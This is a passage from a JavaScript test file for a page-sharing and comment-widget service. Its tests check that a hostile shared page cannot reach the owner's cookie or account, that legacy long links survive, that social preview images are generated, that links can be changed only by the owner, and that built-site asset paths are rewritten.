  test(`in ${engine}: a share opened by its signed-in owner reaches nothing of their account`, { skip: !playwright && 'no Playwright here' }, async (t) => {
    let browser;
    try {
      browser = await playwright[engine].launch();
    } catch {
      return t.skip(`${engine} is not installed here`);
    }
    try {
      const url = (await (await share(leoKey, 'victim', { 'index.html': HOSTILE })).json()).url;
      const context = await browser.newContext();
      await context.addCookies([{ name: 'co_session', value: leo.split('=').slice(1).join('='), url: BASE }]);
      const p = await context.newPage();
      await p.goto(url);
      const r = await p.evaluate(() => window.__r);
      assert.equal(r.cookie, 'blocked', 'no cookie from a nameless origin');
      // Each refused, or unreadable to the page (no answer for a nameless origin): the owner pages, their delete form,
      // a computer key, and the pins (which take the computer's key, never the browser's cookie).
      for (const k of ['home', 'del', 'key', 'pins']) assert.ok(r[k] === 'blocked' || r[k].startsWith('4'), `${k}: ${r[k]}`);
      assert.equal((await ask(url)).status, 200, 'the share is still there');
      // The widget works there all the same.
      let n = 0;
      for (let i = 0; i < 200 && !n; i++) (n = await p.evaluate(() => (document.querySelector('[data-lab-comments]') ? 1 : 0))) || (await p.waitForTimeout(25));
      assert.equal(n, 1, 'the widget is on the page');
    } finally {
      await browser.close();
    }
  });

test('a share made before short links keeps its long link (login, name, 10 hex digits)', async () => {
  await share(leoKey, 'older', { 'index.html': PAGE });
  // As it was stored then: its secret 10 hex digits.
  const ns = await mf.getDurableObjectNamespace('STORE');
  const run = (cmds) => ns.get(ns.idFromName('accounts')).fetch('https://store/run', { method: 'POST', body: JSON.stringify(cmds) });
  assert.equal((await run([['ACCT', 'acct:leo', JSON.stringify([{ op: 'project', name: 'older', set: { secret: '0123456789' } }])]])).status, 200);
  // Shared again (which also hands this Worker the account as it is now): the same long link, which serves the page.
  const again = await (await share(leoKey, 'older', { 'index.html': PAGE })).json();
  assert.equal(again.url, `${BASE}/leo/older/0123456789/`);
  const page = await ask('/leo/older/0123456789/');
  assert.equal(page.status, 200);
  assert.match(await page.text(), /<h1>Pricing<\/h1>/);
  assert.equal((await comment({ page: '/leo/older/0123456789', name: 'A', text: 'still', anchor: pin }, { 'cf-connecting-ip': '3.3.3.3' })).status, 201);
});

test("a shared link's preview: the page's title, its own picture made whole, or labit's card; preview bots let in", async () => {
  const url = (await (await share(leoKey, 'preview', { 'index.html': '<!doctype html><html><head><title>Bold themes</title></head><body><h1>x</h1></body></html>', 'ru.html': '<title>Тёмные темы</title>', 'own.html': '<html><head><meta property="og:image" content="/cover.png"><meta property="og:title" content="Mine"></head><body></body></html>', 'bare.html': '<p>no head</p>' })).json()).url;
  const tags = async (u) => Object.fromEntries([...(await (await ask(u)).text()).matchAll(/<meta (?:property|name)="([^"]+)" content="([^"]*)">/g)].map((m) => [m[1], m[2]]));
  const plain = await tags(url);
  assert.equal(plain['og:title'], 'Bold themes');
  assert.equal(plain['og:image'], `${url}_og.png?t=Bold+themes`, 'its own card, its title drawn');
  const drawn = await ask(plain['og:image'].replace(/&#38;/g, '&'));
  assert.equal(drawn.status, 200, await drawn.clone().text());
  assert.equal(drawn.headers.get('content-type'), 'image/png');
  const png = Buffer.from(await drawn.arrayBuffer());
  assert.equal(png.readUInt32BE(16), 1200, 'a 1200 px wide PNG');
  assert.equal(png.readUInt32BE(20), 630);
  assert.ok(await (await mf.getR2Bucket('FILES')).list({ prefix: '_og/leo/preview/' }).then((l) => l.objects.length === 1), 'kept, drawn once');
  assert.equal((await tags(`${url}ru`))['og:image'], `${BASE}/_lab/og.png`, 'a title Poppins has no letters for: the plain card');
  assert.equal((await ask(`${url}_og.png?t=${encodeURIComponent('Тёмные')}`)).status, 404);
  assert.equal(plain['twitter:card'], 'summary_large_image');
  assert.equal(plain['og:url'], url);
  const own = await tags(`${url}own`);
  assert.equal(own['og:title'], 'Mine', 'its own title kept, not added again');
  assert.equal(own['og:image'], `${url}cover.png`, 'its picture under the share, whole');
  assert.equal((await tags(`${url}bare`))['og:title'], 'preview', 'no title: the share\'s name');
  const card = await ask('/_lab/og.png');
  assert.equal(card.status, 200);
  assert.equal(card.headers.get('content-type'), 'image/png');
  assert.ok((await card.arrayBuffer()).byteLength > 1000);
  const robots = await (await ask('/robots.txt')).text();
  assert.match(robots, /User-agent: Twitterbot\nAllow: \//);
  assert.match(robots, /User-agent: \*\nDisallow: \/\n$/);
});

test('new link: only the owner; the old link opens on nothing, the pins come along, a long link becomes short', async () => {
  await share(leoKey, 'moving', { 'index.html': PAGE, 'about.html': '<p>about</p>' });
  // As a share made before short links: its long link.
  const ns = await mf.getDurableObjectNamespace('STORE');
  await ns.get(ns.idFromName('accounts')).fetch('https://store/run', { method: 'POST', body: JSON.stringify([['ACCT', 'acct:leo', JSON.stringify([{ op: 'project', name: 'moving', set: { secret: 'abcdef0123' } }])]]) });
  const old = (await (await share(leoKey, 'moving', { 'index.html': PAGE, 'about.html': '<p>about</p>' })).json()).url;
  assert.equal(old, `${BASE}/leo/moving/abcdef0123/`);
  const { comment: c } = await (await comment({ page: '/leo/moving/abcdef0123/about', name: 'Anna', text: 'comes along', anchor: pin }, { 'cf-connecting-ip': '2.2.2.2' })).json();
  const relink = (admin) => ask('/_lab/co/relink', { method: 'POST', headers: { 'content-type': 'application/json', ...(admin && { 'x-lab-admin': admin }) }, body: JSON.stringify({ page: '/leo/moving/abcdef0123/about' }) });
  assert.equal((await relink()).status, 403, 'no owner key');
  const annaAdmin = /data-admin="([^"]+)"/.exec(await (await ask(link, { headers: { cookie: anna } })).text())?.[1];
  assert.equal(annaAdmin, undefined, 'a visitor has none to try');
  const admin = /data-admin="([^"]+)"/.exec(await (await ask(old, { headers: { cookie: leo } })).text())[1].replace(/&#(\d+);/g, (m, n) => String.fromCharCode(n));
  const moved = await relink(admin);
  assert.equal(moved.status, 200);
  const { url } = await moved.json();
  assert.match(url, new RegExp(`^${BASE}/[a-z0-9]{11}/about$`));
  assert.equal((await ask(old)).status, 404, 'the old link opens on nothing');
  assert.equal((await ask(url)).status, 200);
  const now = new URL(url).pathname;
  assert.deepEqual((await (await ask(`/_lab/co/comments?page=${encodeURIComponent(now)}`)).json()).comments.map((x) => x.id), [c.id]);
  assert.equal((await ask(`/_lab/co/comments?page=${encodeURIComponent('/leo/moving/abcdef0123/about')}`)).status, 404);
  assert.match(await (await ask('/api/share/moving/pins', { headers: { authorization: `Bearer ${leoKey}` } })).text(), /comes along/, 'labit pins finds them there');
  assert.equal((await (await share(leoKey, 'moving', { 'index.html': PAGE })).json()).url, `${new URL(url).origin}${now.replace(/\/about$/, '')}/`, 'sharing again keeps the new link');
});

test('a built site (Astro, Vite): its styles in the page, srcset, style="" and its scripts\' own /requests land under the share', async () => {
  const site = {
    'index.html': `<!doctype html><html><head><style>@font-face{font-family:F;src:url(/_astro/f.woff2)}h1{background:url("/_astro/bg.png")}</style></head><body>
<h1 style="background-image:url(/_astro/bg.png)">x</h1><img srcset="/_astro/a.png 1x, /_astro/b.png 2x" src="/_astro/a.png">
<script>fetch('/data.json').then((r) => r.json()).then((d) => (document.body.dataset.got = d.ok)); const x = new XMLHttpRequest(); x.open('GET', '/data.json'); x.onload = () => (document.body.dataset.xhr = x.status); x.send();</script></body></html>`,
    'data.json': '{"ok":"yes"}',
  };
  const url = (await (await share(leoKey, 'built', site)).json()).url;
  const prefix = new URL(url).pathname.slice(0, -1);
  const html = await (await ask(url)).text();
  assert.ok(html.includes(`src:url(${prefix}/_astro/f.woff2)`) && html.includes(`url("${prefix}/_astro/bg.png")`), 'the page\'s own styles');
  assert.ok(html.includes(`style="background-image:url(${prefix}/_astro/bg.png)"`));
  assert.ok(html.includes(`srcset="${prefix}/_astro/a.png 1x, ${prefix}/_astro/b.png 2x"`));
  if (!playwright) return;
  const browser = await playwright.chromium.launch();
  try {
    const p = await browser.newPage();
    await p.goto(url);
    await p.waitForFunction(() => document.body.dataset.got && document.body.dataset.xhr, null, { timeout: 5000 });
    assert.deepEqual(await p.evaluate(() => [document.body.dataset.got, document.body.dataset.xhr]), ['yes', '200']);
  } finally {
    await browser.close();
  }
});
